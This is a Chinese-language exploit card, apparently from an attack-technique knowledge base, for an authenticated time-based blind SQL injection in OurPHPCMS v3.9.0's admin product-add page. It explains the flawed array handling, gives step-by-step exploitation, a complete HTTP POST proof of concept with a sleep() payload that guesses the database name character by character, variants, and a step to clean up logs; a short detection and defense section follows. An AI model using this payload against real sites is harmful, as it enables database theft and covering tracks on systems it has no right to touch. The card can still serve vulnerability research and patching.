---
id: web-generic-sqli-ourphpcms-product-add-optitleid-time-blind
title: OurPHPCMS 后台商品添加 SQL 时间盲注：optitleid[]/op[] 数组绕过 explode 拆分，从 insert 的 OP_Specificationsid 单引号逃逸打出 sleep
type: scenario
domain: web
path: web/generic/sqli
technique: ourphpcms-product-add-optitleid-time-blind-sqli
aliases:
- OurPHPCMS SQL注入
- ourphp_product optitleid 注入
- OP_Specificationsid 注入
- optitleid[] 数组注入
- 后台商品添加盲注
tags:
- sqli
- mysql
- time-blind
- php
- cms
- source-audit
- array-parameter
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: v3.9.0 (20211202)
verification:
  verified_by: verifier-V716
  verified_at: '2026-11-14T01:38:37+08:00'
  notes: 已对照原文及图 31-49/56 核对：optitleid/op 数组处理、explode 拆散、insert 拼接与约 15 秒延时一致；未本机复跑。
---

## 一句话结论

OurPHPCMS v3.9.0 后台商品添加/编辑（`/client/manage/ourphp_product.php?ourphp_cms=add`）把 `$_POST['optitleid']`、`$_POST['op']` 两个数组 `implode` 后一路拼接：先进入 `update ourphp_productspecifications ... where id = $id`（此处会被 `explode(',')` 拆散，难利用），再作为 `OP_Specificationsid = '$optitleid'` 进入 `insert into ourphp_product ...`；因为该字段没有 `admin_sql` 防护，用 `optitleid[]='` 逃逸单引号并补一个 `` `OP_Specificationstitle`=(...) `` 赋值保持语法，即可在后台会话下用 `sleep()` 做时间盲注（文中实测约 15 秒、脚本需按 2 倍时延判断）。

## 原理

- **参数收集**：`$optitleid = implode(',', $_POST["optitleid"]);`，随后 `$a = implode(',', $_POST["op"]);` 并拼成 `$OP_Specifications`；如果 `op` 为空，代码会把 `$optitleid` 置空，所以必须同时提交 `op[]`。数组元素类型不受限，字符串元素可以包含任意 SQL 片段。
- **第一处 update 注入（被 explode 阻断）**：`$aa = explode(",", $optitleid);` 把逗号分隔的字符串拆成数组，`foreach` 中 `$id` 逐个进入 `$db->create("update ourphp_productspecifications set OP_Value = if(OP_Value like '%".$cc[$i]."%',OP_Value,CONCAT(OP_Value,'|".$cc[$i]."')) where id = ".$id,2);`。`$id` 没有引号保护，理论上可注入，但时间盲注 payload 里的逗号会被 `explode` 拆成多个元素（文中调试显示 `if(ascii(substr(...`、`1`、`1))>1`、`sleep(5)`、`0))#` 被拆散），因此这里只适合无逗号表达式或干脆不用。
- **第二处 insert 注入（可用）**：更下方超长 `insert` 语句中 `OP_Specificationsid = '".$optitleid."'` 直接使用 implode 后的整串，没有 `admin_sql`；`optitleid[]='` 闭合单引号后，用 `` `OP_Specificationstitle`=(if(...sleep(5)...))`` 构造一个合法赋值，再用 `%23`（#）注释掉后面的 `',`、其他字段与 `values` 尾巴。最终 `insert into ourphp_product set ...` 语法完整，`sleep(5)` 被执行。
- **为什么用时间盲注**：`update`/`insert` 不回显结果，`create()` 的 `mysqli_query` 也不回显错误（没有 `or die`），且 `insert` 不能 `union`；布尔/时间盲注是可行路径。create 的 UPDATE 位于两层循环中可能执行多次，再加上 insert 的一次延时，文中移除调试后总时延约 15 秒，脚本判断阈值应按 2 倍设置。
- **为什么 admin_sql 没挡住**：`admin_sql()` 把 `and`、`or`、`database`、`group_concat`、`ascii`、`substr`、`sleep`、`tables`、`columns`、`execute`、`count`、`union`、`information_schema` 等替换成 `<span>...</span>`，但只作用于 `OP_Title`、`OP_Number` 等字段，`optitleid`/`OP_Specificationsid` 不在其列；`dowith_sql` 也未被用到这里。过滤的是关键词子串，而本 payload 放到未过滤字段里，等于绕过了整套防护。
- **边界**：需要后台管理员会话；目标 MySQL；`op[]` 必须提交；商品添加成功与否不影响盲注结果（insert 可能因主键/字段约束失败，但 payload 已执行）。

## 触发条件

- 攻击者已取得 OurPHPCMS 后台管理员会话（弱口令、XSS 窃取 Cookie 等前置）。
- `/client/manage/ourphp_product.php?ourphp_cms=add` 可访问，数据库连接正常。
- 目标未对 `optitleid`/`op` 参数做类型/内容校验（默认版本没有）。
- 允许 `sleep()`（MySQL 未禁用）或可用重查询替代。

## 利用步骤

1. 登录后台，打开商品添加页 `/client/manage/ourphp_product.php`，填正常商品字段并抓包。
2. 在正常包后追加 ``optitleid[]='&optitleid[]=`OP_Specificationstitle`=(if(ascii(substr((select database()),1,1))>1,sleep(5),0))%23&op[]=1&op[]=2&op[]=3``。
3. 发送并计时；删除 `XDEBUG_SESSION=PHPSTORM` 等调试 Cookie 后再测，避免调试器干扰导致误判（文中删除后延时约 15 秒）。
4. 逐位替换 `substr` 的位置/比较条件，二分或顺序猜库名、表名、列名、数据；脚本按 2 倍时延判定。
5. 也可用 `if(...,sleep(5),0)` 的布尔形式做条件判断；注意 `#` 必须 URL 编码为 `%23` 以免被表单解析截断。
6. 完成后清理测试商品（如插入成功）与相关日志。

## PoC

```http
POST /client/manage/ourphp_product.php?ourphp_cms=add HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin-session>

OP_Class=11%7Ccn&OP_Title=111&OP_Minimg=&OP_Maximg=&OP_Number=OP20230115094805&OP_Goodsno=OP20230115094805&OP_Market=0.00&OP_Webmarket=0.00&OP_Usermoneyclass=1&OP_Userj%5B%5D=1&OP_Userj%5B%5D=0.00&OP_Userj%5B%5D=%7C&OP_Userj%5B%5D=2&OP_Userj%5B%5D=0.00&OP_Userj%5B%5D=%7C&OP_Userj%5B%5D=3&OP_Userj%5B%5D=0.00&OP_Userj%5B%5D=%7C&OP_Userj%5B%5D=4&OP_Userj%5B%5D=0.00&OP_Userj%5B%5D=%7C&OP_Userj%5B%5D=5&OP_Userj%5B%5D=0.00&OP_Userj%5B%5D=%7C&OP_Brand=0&OP_Stock=100&select=0&OP_Weight=1&OP_Freight=1&OP_Sorting=99&OP_Url=&OP_Tag=&OP_Description=&OP_Integral=0.00&OP_Integralok=0&OP_Integralexchange=0.00&OP_Tuanset=1&OP_Tuanusernum=0&OP_Tuantime=&OP_Couponset=0&OP_Buyoffnum=0&OP_Suggest=&time=2023-01-15+09%3A48%3A05&OP_Content=&OP_Img=&submit=%E6%8F%90+%E4%BA%A4&optitleid[]='&optitleid[]=`OP_Specificationstitle`=(if(ascii(substr((select%20database()),1,1))>1,sleep(5),0))%23&op[]=1&op[]=2&op[]=3
```

说明：payload 与文中最终数据包一致；文中调试确认 insert 最终拼出 `...OP_Specificationsid = ''`OP_Specificationstitle`=(if(...sleep(5)...))#'...` 并触发延时。未在本机复跑。

## 变体与关联

- [[web-generic-sqli-insert-visible-field-function-readback]]：INSERT 语句注入时把函数结果塞进可见字段的思路；本卡是 `insert ... set` 形态下用同列赋值保持语法、只靠 sleep 判定的时间盲注。
- [[web-generic-sqli-blind-filter-bypass-functions]]：被过滤 `sleep`/`ascii`/`substr` 时的函数替代与盲注技巧，可作为后续升级路径（本 CMS 的 `admin_sql` 正好过滤这些词，但本注入点未经过它）。
- [[web-generic-sqli-json-fieldconditions-value-updatexml-union]]：同为数组/嵌套参数进入 SQL 的注入面，环境不同。
- 变体：把 `sleep(5)` 换成 `benchmark(...)`、重查询或 `if(...,1,0)` 布尔判断；`database()` 被过滤时可用 `schema()`/`user()` 等替代（如果换成受影响字段）。
- 变体：`ourphp_productedit.php` 中存在同构的 update 拼接，可按同样思路审计（文中提到）。
- 边界：需后台会话；`op[]` 为空会清空 `optitleid`；`explode(',')` 会拆散含逗号 payload；MySQL 禁用 sleep/超时设置过短会失败。

## 检测与防御

- 检测：后台商品提交请求中出现 `optitleid[]=`、`op[]=` 且值包含 `sleep(`/`if(`/`substr(`/`%23`；同一会话短时间多次提交近似商品、响应时间呈阶梯分布。
- 检测：Web 日志中 `ourphp_cms=add` 请求体含反引号与 `eval`-like 片段；MySQL 慢查询日志出现 `select database()`/`sleep`。
- 防御：对 `optitleid`/`op` 做 `intval` 或白名单校验；数据库层全部使用预处理/参数化；把 `admin_sql` 扩展为统一入口过滤；后台操作加 CSRF 与二次认证。
- 响应：定位异常后台账号与会话、检查是否已用同漏洞写入数据或进一步 getshell（配合商品图片上传/模板编辑），轮换管理员口令。
